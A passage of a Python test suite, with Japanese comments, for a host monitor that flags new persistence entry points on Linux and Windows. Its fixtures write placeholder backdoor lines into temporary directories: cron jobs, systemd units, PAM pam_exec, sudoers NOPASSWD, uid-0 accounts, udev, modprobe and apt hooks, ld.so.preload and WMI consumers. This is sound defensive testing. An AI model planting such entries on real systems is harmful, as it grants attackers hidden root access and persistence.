                 {"CommandLineTemplate":
                      "evil-marker.exe /quiet"}),
                known[2],
                ("ActiveScriptEventConsumer", "ScriptConsumer",
                 {"ScriptText": "evil-marker2",
                  "ScriptingEngine": "VBScript"})]
            findings = check(baseline_path,
                             wmi_entries=changed)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-WMI-PERSISTENCE-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            self.assertEqual(
                check(baseline_path, wmi_entries=[]), [])
            # スクリプト本文は大文字小文字だけでも実行内容の
            # 変更として数える
            script = [("ActiveScriptEventConsumer", "S",
                       {"ScriptText": "Run A"})]
            write_baseline(
                guardian.windows_wmi_persistence_hashes(script))
            findings = check(
                baseline_path,
                wmi_entries=[("ActiveScriptEventConsumer", "S",
                              {"ScriptText": "Run a"})])
            self.assertEqual(findings[0].count, 1)
            bad = [("__EventFilter", "F", {"Query": b"bytes"})]
            findings = check(baseline_path, wmi_entries=bad)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WINDOWS-WMI-PERSISTENCE-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, wmi_entries=changed), [])

    def test_ld_preload_unregistered(self):
        # ld.so.preload への追加・実体の中身差し替え・
        # ld.so.conf 検索パス追加は、全プログラムへの注入・
        # 解決先変更として boundary。登録済みだけ、コメント
        # 変更、減った分、登録が無い旧 baseline は沈黙、
        # FIFO は UNKNOWN、中身・パスは所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            baseline_path = os.path.join(tmp, "baseline.json")
            lib = os.path.join(tmp, "libknown.so")
            pathlib.Path(lib).write_bytes(b"known")
            preload = os.path.join(tmp, "ld.so.preload")
            pathlib.Path(preload).write_text(
                lib + "\n", encoding="utf-8")
            conf = os.path.join(tmp, "ld.so.conf")
            pathlib.Path(conf).write_text(
                "# comment\n/usr/lib/known\n",
                encoding="utf-8")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_ld_preload": hashes}, f)

            check = orina_patrol.check_ld_preload
            write_baseline(guardian.ld_preload_hashes(
                preload, [conf]))
            self.assertEqual(
                check(baseline_path, preload, [conf]), [])
            with open(conf, "a", encoding="utf-8") as f:
                f.write("# only comment\n\n")
            self.assertEqual(
                check(baseline_path, preload, [conf]), [])
            evil = os.path.join(tmp, "libevil-marker.so")
            pathlib.Path(evil).write_bytes(b"evil")
            with open(preload, "a", encoding="utf-8") as f:
                f.write(evil + "\n")
            with open(conf, "a", encoding="utf-8") as f:
                f.write("/tmp/evil-marker-lib\n")
            findings = check(baseline_path, preload, [conf])
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-LD-PRELOAD-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertNotIn("evil-marker", findings[0].summary)
            # 同じパスの中身だけ差し替えても所見になる
            pathlib.Path(preload).write_text(
                lib + "\n", encoding="utf-8")
            pathlib.Path(conf).write_text(
                "/usr/lib/known\n", encoding="utf-8")
            pathlib.Path(lib).write_bytes(b"replaced")
            findings = check(baseline_path, preload, [conf])
            self.assertEqual(findings[0].count, 1)
            pathlib.Path(lib).write_bytes(b"known")
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent"), []), [])
            fifo = os.path.join(tmp, "fifo")
            os.mkfifo(fifo)
            findings = check(baseline_path, fifo, [conf])
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-LD-PRELOAD-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(
                check(baseline_path, preload, [conf]), [])

    def test_system_cron_unregistered(self):
        # /etc/crontab・cron.d の行追加と cron.daily の実行
        # スクリプト追加・実行権限付与は、root 等で定期実行
        # される入口として boundary。登録済みだけ、コメント
        # 変更、実行側が拾わない名前、減った分、登録が無い
        # 旧 baseline は沈黙、FIFO は UNKNOWN、中身・名前は
        # 所見へ残らない。あわせて所見の verdict が引ける
        # (RULES に無い rule_id は巡回集計で落ちる)
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            os.makedirs(os.path.join(etc, "cron.d"))
            os.makedirs(os.path.join(etc, "cron.daily"))
            pathlib.Path(os.path.join(etc, "crontab")).write_text(
                "# comment\nSHELL=/bin/sh\n"
                "17 * * * * root run-parts /etc/cron.hourly\n",
                encoding="utf-8")
            script = os.path.join(etc, "cron.daily", "known")
            pathlib.Path(script).write_text(
                "#!/bin/sh\ntrue\n", encoding="utf-8")
            os.chmod(script, 0o755)
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_system_cron": hashes}, f)

            check = orina_patrol.check_system_cron
            write_baseline(guardian.system_cron_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            with open(os.path.join(etc, "crontab"), "a",
                      encoding="utf-8") as f:
                f.write("# only comment\n\n")
            # run-parts / cron が拾わない名前は鳴らさない
            pathlib.Path(os.path.join(
                etc, "cron.daily", "backup.bak")).write_text(
                "x\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(os.path.join(
                etc, "cron.d", "evil-marker")).write_text(
                "* * * * * root /tmp/evil-marker\n",
                encoding="utf-8")
            evil = os.path.join(etc, "cron.daily", "eviljob")
            pathlib.Path(evil).write_text(
                "#!/bin/sh\n/tmp/evil-marker\n",
                encoding="utf-8")
            os.chmod(evil, 0o755)
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-CRON-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            # 実行権限だけの付与も入口の変化として数える
            os.remove(os.path.join(etc, "cron.d", "evil-marker"))
            os.remove(evil)
            os.chmod(script, 0o644)
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            write_baseline(guardian.system_cron_hashes(etc))
            os.chmod(script, 0o755)
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(etc, "cron.d", "fifo"))
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-CRON-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
        for rule_id in ("R-ORINA-LD-PRELOAD-NEW",
                        "R-ORINA-LD-PRELOAD-UNKNOWN",
                        "R-ORINA-WINDOWS-WMI-PERSISTENCE-NEW",
                        "R-ORINA-WINDOWS-WMI-PERSISTENCE-UNKNOWN"):
            self.assertIn(rule_id, orina_patrol.RULES)


    def test_system_units_unregistered(self):
        # /etc/systemd/system のユニット追加・ExecStart書き換え・
        # 有効化リンク・drop-in追加は root 等で起動・定期実行
        # される入口として boundary。登録済みだけ、控え (.bak)、
        # 減った分、登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN、中身・名前は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            units = os.path.join(tmp, "system")
            os.makedirs(os.path.join(
                units, "multi-user.target.wants"))
            pathlib.Path(os.path.join(
                units, "known.service")).write_text(
                "[Service]\nExecStart=/bin/true\n",
                encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_system_units": hashes}, f)

            check = orina_patrol.check_system_units
            write_baseline(guardian.system_unit_hashes([units]))
            self.assertEqual(check(baseline_path, [units]), [])
            pathlib.Path(os.path.join(
                units, "known.service.bak")).write_text(
                "x\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, [units]), [])
            pathlib.Path(os.path.join(
                units, "evil-marker.service")).write_text(
                "[Service]\nExecStart=/tmp/evil-marker\n",
                encoding="utf-8")
            os.symlink(
                "../evil-marker.service",
                os.path.join(units, "multi-user.target.wants",
                             "evil-marker.service"))
            os.makedirs(os.path.join(units, "known.service.d"))
            pathlib.Path(os.path.join(
                units, "known.service.d", "override.conf")
            ).write_text(
                "[Service]\nExecStart=/tmp/evil-marker\n",
                encoding="utf-8")
            findings = check(baseline_path, [units])
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-UNIT-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            # 既存ユニットの書き換えだけでも数える
            os.remove(os.path.join(units, "evil-marker.service"))
            os.remove(os.path.join(
                units, "multi-user.target.wants",
                "evil-marker.service"))
            os.remove(os.path.join(
                units, "known.service.d", "override.conf"))
            pathlib.Path(os.path.join(
                units, "known.service")).write_text(
                "[Service]\nExecStart=/tmp/evil-marker\n",
                encoding="utf-8")
            findings = check(baseline_path, [units])
            self.assertEqual(findings[0].count, 1)
            self.assertEqual(
                check(baseline_path,
                      [os.path.join(tmp, "absent")]), [])
            os.mkfifo(os.path.join(units, "fifo.service"))
            findings = check(baseline_path, [units])
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-UNIT-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, [units]), [])



    def test_pam_config_unregistered(self):
        # /etc/pam.d への pam_exec 追加・制御フラグ書き換え・
        # /etc/security 設定追加は次の認証で実行・迂回される
        # 入口として boundary。登録済みだけ、コメント・控え
        # (.bak)、減った分、登録が無い旧 baseline は沈黙、
        # FIFO は UNKNOWN、中身・名前は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            os.makedirs(os.path.join(etc, "pam.d"))
            os.makedirs(os.path.join(etc, "security"))
            sshd = os.path.join(etc, "pam.d", "sshd")
            pathlib.Path(sshd).write_text(
                "# comment\n"
                "auth required pam_unix.so\n"
                "session required pam_limits.so\n",
                encoding="utf-8")
            pathlib.Path(os.path.join(
                etc, "security", "limits.conf")).write_text(
                "* soft nofile 1024\n", encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_pam_config": hashes}, f)

            check = orina_patrol.check_pam_config
            write_baseline(guardian.pam_config_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(sshd + ".bak").write_text(
                "auth sufficient pam_permit.so\n",
                encoding="utf-8")
            pathlib.Path(sshd).write_text(
                "# comment changed\n"
                "auth required pam_unix.so\n"
                "session required pam_limits.so\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, etc), [])
            with open(sshd, "a", encoding="utf-8") as f:
                f.write("auth optional pam_exec.so "
                        "command=/tmp/evil-marker\n")
            pathlib.Path(os.path.join(
                etc, "security", "pam_env.conf")).write_text(
                "evil-marker DEFAULT=1\n", encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PAM-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            # 既存行の制御フラグ書き換えだけでも数える
            pathlib.Path(sshd).write_text(
                "auth sufficient pam_unix.so\n"
                "session required pam_limits.so\n",
                encoding="utf-8")
            os.remove(os.path.join(
                etc, "security", "pam_env.conf"))
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(etc, "pam.d", "fifo-svc"))
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PAM-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
            for rule_id in ("R-ORINA-PAM-CONFIG-NEW",
                            "R-ORINA-PAM-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_sudoers_config_unregistered(self):
        # sudoers.d への NOPASSWD 追加・既存行の書き換えは
        # 次の sudo で root が開く入口として boundary。
        # 登録済みだけ、コメント・sudo が拾わない名前
        # (. を含む)、減った分、登録が無い旧 baseline は
        # 沈黙、FIFO は UNKNOWN、中身・名前は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            os.makedirs(os.path.join(etc, "sudoers.d"))
            main = os.path.join(etc, "sudoers")
            pathlib.Path(main).write_text(
                "# comment\n"
                "root ALL=(ALL:ALL) ALL\n"
                "@includedir /etc/sudoers.d\n",
                encoding="utf-8")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_sudoers_config": hashes}, f)

            check = orina_patrol.check_sudoers_config
            write_baseline(guardian.sudoers_config_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(os.path.join(
                etc, "sudoers.d", "evil.bak")).write_text(
                "evil-marker ALL=(ALL) NOPASSWD: ALL\n",
                encoding="utf-8")
            pathlib.Path(main).write_text(
                "# comment changed\n"
                "root ALL=(ALL:ALL) ALL\n"
                "@includedir /etc/sudoers.d\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(os.path.join(
                etc, "sudoers.d", "evil-marker")).write_text(
                "evil-marker ALL=(ALL) NOPASSWD: ALL\n",
                encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SUDOERS-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 1)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            # 既存行の書き換えだけでも数える
            os.remove(os.path.join(
                etc, "sudoers.d", "evil-marker"))
            pathlib.Path(main).write_text(
                "root ALL=(ALL:ALL) NOPASSWD: ALL\n"
                "@includedir /etc/sudoers.d\n",
                encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(etc, "sudoers.d", "fifo-x"))
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SUDOERS-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
            for rule_id in ("R-ORINA-SUDOERS-CONFIG-NEW",
                            "R-ORINA-SUDOERS-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_privileged_accounts_unregistered(self):
        # uid 0 アカウント追加・特権グループへのメンバー追加・
        # 既存アカウントの uid 書き換えは、次のログインから
        # 特権が開く入口として boundary。登録済みだけ、
        # ログインできないシステムアカウント追加、特権でない
        # グループ変更、GECOS 変更、メンバー順序変更、減った
        # 分、登録が無い旧 baseline は沈黙、FIFO は UNKNOWN、
        # 名前・メンバーは所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            os.makedirs(etc)
            passwd = os.path.join(etc, "passwd")
            group = os.path.join(etc, "group")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_privileged_accounts": hashes}, f)

            def write_files(passwd_text, group_text):
                pathlib.Path(passwd).write_text(
                    passwd_text, encoding="utf-8")
                pathlib.Path(group).write_text(
                    group_text, encoding="utf-8")

            base_passwd = (
                "root:x:0:0:root:/root:/bin/bash\n"
                "daemon:x:1:1:daemon:/usr/sbin:"
                "/usr/sbin/nologin\n"
                "alice:x:1000:1000:Alice:/home/alice:"
                "/bin/bash\n")
            base_group = (
                "root:x:0:\n"
                "sudo:x:27:alice\n"
                "users:x:100:alice\n")
            check = orina_patrol.check_privileged_accounts
            write_files(base_passwd, base_group)
            write_baseline(
                guardian.privileged_account_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            # 鳴らさない変更だけを重ねる
            write_files(
                base_passwd.replace("Alice", "Alice L.")
                + "svc-x:x:999:999::/nonexistent:"
                  "/usr/sbin/nologin\n",
                "root:x:0:\n"
                "sudo:x:27:alice\n"
                "users:x:100:alice,bob\n")
            self.assertEqual(check(baseline_path, etc), [])
            # uid 0 追加と特権グループへのメンバー追加
            write_files(
                base_passwd
                + "evil-marker:x:0:0::/root:/bin/bash\n",
                "root:x:0:\n"
                "sudo:x:27:alice,evil-marker\n"
                "users:x:100:alice\n")
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PRIVILEGED-ACCOUNT-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            self.assertNotIn("alice", findings[0].summary)
            # 既存アカウントの uid 書き換えだけでも数える
            write_files(
                base_passwd.replace(
                    "alice:x:1000:", "alice:x:0:"),
                base_group)
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            # メンバー順序だけの変更と、減る分は沈黙
            write_files(
                "root:x:0:0:root:/root:/bin/bash\n",
                "root:x:0:\n"
                "sudo:x:27:alice\n"
                "users:x:100:alice\n")
            self.assertEqual(check(baseline_path, etc), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.remove(passwd)
            os.mkfifo(passwd)
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-PRIVILEGED-ACCOUNT-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
            for rule_id in (
                    "R-ORINA-PRIVILEGED-ACCOUNT-NEW",
                    "R-ORINA-PRIVILEGED-ACCOUNT-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_udev_rules_unregistered(self):
        # RUN+= 行の追加・既存行の書き換え・空ファイルによる
        # 覆い隠しは、次のデバイスイベントで root 実行や
        # デバイス到達の変更になる入口として boundary。
        # 登録済みだけ、コメント変更、.rules 以外の追加、
        # 減った分、登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN、中身・名前は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            rules_dir = os.path.join(etc, "udev", "rules.d")
            os.makedirs(rules_dir)
            rule = os.path.join(rules_dir, "60-base.rules")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_udev_rules": hashes}, f)

            base = ('# comment\n'
                    'SUBSYSTEM=="usb", MODE="0660"\n')
            check = orina_patrol.check_udev_rules
            pathlib.Path(rule).write_text(base, encoding="utf-8")
            write_baseline(guardian.udev_rule_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            # 鳴らさない変更だけを重ねる
            pathlib.Path(rule).write_text(
                base.replace("# comment", "# other"),
                encoding="utf-8")
            pathlib.Path(os.path.join(
                rules_dir, "99-note.txt")).write_text(
                'RUN+="/bin/evil-marker"\n', encoding="utf-8")
            self.assertEqual(check(baseline_path, etc), [])
            # RUN+= の追加と空ファイルの覆い隠し
            pathlib.Path(os.path.join(
                rules_dir, "99-evil-marker.rules")).write_text(
                'SUBSYSTEM=="usb", RUN+="/bin/evil-marker"\n',
                encoding="utf-8")
            pathlib.Path(os.path.join(
                rules_dir, "70-mask.rules")).write_text(
                "# only a comment\n", encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-UDEV-RULE-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            # 既存行の MODE 書き換えだけでも数える
            os.remove(os.path.join(
                rules_dir, "99-evil-marker.rules"))
            os.remove(os.path.join(rules_dir, "70-mask.rules"))
            pathlib.Path(rule).write_text(
                base.replace('MODE="0660"', 'MODE="0666"'),
                encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            # 減る分と置き場が無い場合は沈黙
            os.remove(rule)
            self.assertEqual(check(baseline_path, etc), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(rule)
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-UDEV-RULE-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
            for rule_id in ("R-ORINA-UDEV-RULE-NEW",
                            "R-ORINA-UDEV-RULE-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_kernel_module_config_unregistered(self):
        # modprobe.d の install 行追加・modules-load.d 追加・
        # 空ファイルの覆い隠しは、モジュール読み込み・起動時に
        # root 実行になる入口として boundary。登録済みだけ、
        # コメント変更、.conf 以外の追加、減った分、登録が無い
        # 旧 baseline は沈黙、FIFO は UNKNOWN、中身・名前は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            modprobe = os.path.join(etc, "modprobe.d")
            load = os.path.join(etc, "modules-load.d")
            os.makedirs(modprobe)
            os.makedirs(load)
            conf = os.path.join(modprobe, "base.conf")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_kernel_module_config": hashes}, f)

            base = ("# comment\n"
                    "blacklist example_module\n")
            check = orina_patrol.check_kernel_module_config
            pathlib.Path(conf).write_text(base, encoding="utf-8")
            write_baseline(
                guardian.kernel_module_config_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(conf).write_text(
                base.replace("# comment", "# other"),
                encoding="utf-8")
            pathlib.Path(os.path.join(
                modprobe, "note.txt")).write_text(
                "install evil /bin/evil-marker\n",
                encoding="utf-8")
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(os.path.join(
                modprobe, "evil-marker.conf")).write_text(
                "install evil /bin/evil-marker\n",
                encoding="utf-8")
            pathlib.Path(os.path.join(
                load, "mask.conf")).write_text(
                "# only a comment\n", encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-KERNEL-MODULE-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(
                modprobe, "evil-marker.conf"))
            os.remove(os.path.join(load, "mask.conf"))
            pathlib.Path(conf).write_text(
                base.replace("blacklist", "options"),
                encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            os.remove(conf)
            self.assertEqual(check(baseline_path, etc), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(conf)
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-KERNEL-MODULE-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
            for rule_id in (
                    "R-ORINA-KERNEL-MODULE-CONFIG-NEW",
                    "R-ORINA-KERNEL-MODULE-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_apt_config_unregistered(self):
        # apt.conf.d への DPkg::Pre-Invoke 追加・空ファイル追加は
        # 次の apt 実行で root 実行になる入口として boundary。
        # 登録済みだけ、コメント (#・//) 変更、apt が拾わない
        # 名前 (.dpkg-old・~) の追加、減った分、登録が無い旧
        # baseline は沈黙、FIFO は UNKNOWN、中身・名前は所見へ
        # 残らない。行内の // (URL) は有効行として数える
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            parts = os.path.join(etc, "apt", "apt.conf.d")
            os.makedirs(parts)
            conf = os.path.join(parts, "50base")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_apt_config": hashes}, f)

            base = ("# comment\n"
                    "// another comment\n"
                    'Acquire::http::Proxy '
                    '"http://proxy.example:3128";\n')
            check = orina_patrol.check_apt_config
            pathlib.Path(conf).write_text(base, encoding="utf-8")
            write_baseline(guardian.apt_config_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(conf).write_text(
                base.replace("# comment", "# other"),
                encoding="utf-8")
            pathlib.Path(os.path.join(
                parts, "99evil.dpkg-old")).write_text(
                'DPkg::Pre-Invoke {"/bin/evil-marker";};\n',
                encoding="utf-8")
            pathlib.Path(os.path.join(
                parts, "99evil~")).write_text(
                'DPkg::Pre-Invoke {"/bin/evil-marker";};\n',
                encoding="utf-8")
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(os.path.join(
                parts, "99evil-marker")).write_text(
                'DPkg::Pre-Invoke {"/bin/evil-marker";};\n',
                encoding="utf-8")
            pathlib.Path(os.path.join(
                parts, "98empty")).write_text(
                "# only a comment\n", encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-APT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(parts, "99evil-marker"))
            os.remove(os.path.join(parts, "98empty"))
            pathlib.Path(conf).write_text(
                base.replace("proxy.example", "other.example"),
                encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(findings[0].count, 1)
            os.remove(conf)
            self.assertEqual(check(baseline_path, etc), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(conf)
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-APT-CONFIG-UNKNOWN"])
            with open(baseline_path, "w", encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, etc), [])
            for rule_id in (
                    "R-ORINA-APT-CONFIG-NEW",
                    "R-ORINA-APT-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_system_shell_startup_unregistered(self):
        # profile.d への .sh 追加・空ファイル追加は全ユーザーの
        # 次回ログインで走る入口として boundary。登録済みだけ、
        # コメント変更、シェルが拾わない拡張子 (.dpkg-old) の
        # 追加、減った分、登録が無い旧 baseline は沈黙、FIFO は
        # UNKNOWN、中身・名前は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            etc = os.path.join(tmp, "etc")
            parts = os.path.join(etc, "profile.d")
            os.makedirs(parts)
            conf = os.path.join(etc, "bash.bashrc")
            baseline_path = os.path.join(tmp, "baseline.json")

            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump(
                        {"known_sources": [],
                         "known_fingerprints": [],
                         "known_system_shell_startup": hashes}, f)

            base = "# comment\nexport EDITOR=vi\n"
            check = orina_patrol.check_system_shell_startup
            pathlib.Path(conf).write_text(base, encoding="utf-8")
            write_baseline(
                guardian.system_shell_startup_hashes(etc))
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(conf).write_text(
                base.replace("# comment", "# other"),
                encoding="utf-8")
            pathlib.Path(os.path.join(
                parts, "99evil-marker.sh.dpkg-old")).write_text(
                "/bin/evil-marker\n", encoding="utf-8")
            self.assertEqual(check(baseline_path, etc), [])
            pathlib.Path(os.path.join(
                parts, "99evil-marker.sh")).write_text(
                "/bin/evil-marker\n", encoding="utf-8")
            pathlib.Path(os.path.join(
                parts, "98empty.sh")).write_text(
                "# only a comment\n", encoding="utf-8")
            findings = check(baseline_path, etc)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-SYSTEM-SHELL-STARTUP-NEW"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(os.path.join(parts, "99evil-marker.sh"))
